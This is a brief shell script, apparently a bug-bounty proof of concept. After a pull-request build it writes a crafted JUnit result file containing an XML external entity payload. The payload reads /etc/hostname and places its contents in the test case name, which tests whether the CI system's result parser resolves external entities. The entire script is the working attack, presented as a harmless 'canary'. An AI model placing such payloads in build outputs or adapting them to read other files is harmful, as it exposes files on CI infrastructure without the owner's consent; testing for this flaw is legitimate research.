#!/bin/sh
# Security research: emit a single synthetic JUnit result after the PR build.
set -eu

result_dir="${PWD}/build/test-results/bb-ci-boundary"
mkdir -p "$result_dir"

cat > "$result_dir/declaration.xml" <<'DTD'
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY exfil 'BB_CI_BOUNDARY_%file;'>">
%eval;
DTD

cat > "$result_dir/result.xml" <<'XML'
<!DOCTYPE testsuite [<!ENTITY % ext SYSTEM "declaration.xml"> %ext;]>
<testsuite name="bb-ci-boundary" tests="1" failures="1">
  <testcase classname="bb-ci-boundary" name="&exfil;">
    <failure message="synthetic canary">Parser boundary check</failure>
  </testcase>
</testsuite>
XML
